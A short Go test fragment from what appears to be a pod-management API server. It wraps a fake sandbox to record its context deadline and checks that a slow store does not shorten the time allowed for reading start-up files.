// bootDeadline is a sandbox that notes how long it may read start-up files.
type bootDeadline struct {
	*bootFakeSandbox
	until time.Time
}

func (f *bootDeadline) ReadBootFiles(ctx context.Context, pod model.Pod) ([]model.BootFile, string, error) {
	f.until, _ = ctx.Deadline()
	return f.bootFakeSandbox.ReadBootFiles(ctx, pod)
}

// TestBootReadTimeStartsAfterTheStore: a busy store takes nothing from the time that the
// sandbox has to read the start-up files.
func TestBootReadTimeStartsAfterTheStore(t *testing.T) {
	b := newBootAPI(t)
	st, sb := &clearNoted{failingClearStore: b.fst}, &bootDeadline{bootFakeSandbox: b.sb}
	b.serveWith(st, sb)
	b.do("owner", http.MethodPut, "/api/pods/p1", `{"bash_approval_policy":{"mode":"all"}}`, 200)
	if st.at.IsZero() || sb.until.Before(st.at.Add(server.BootAskReadTimeout)) {
		t.Errorf("cleared at %v, the sandbox had until %v", st.at, sb.until)
	}
}
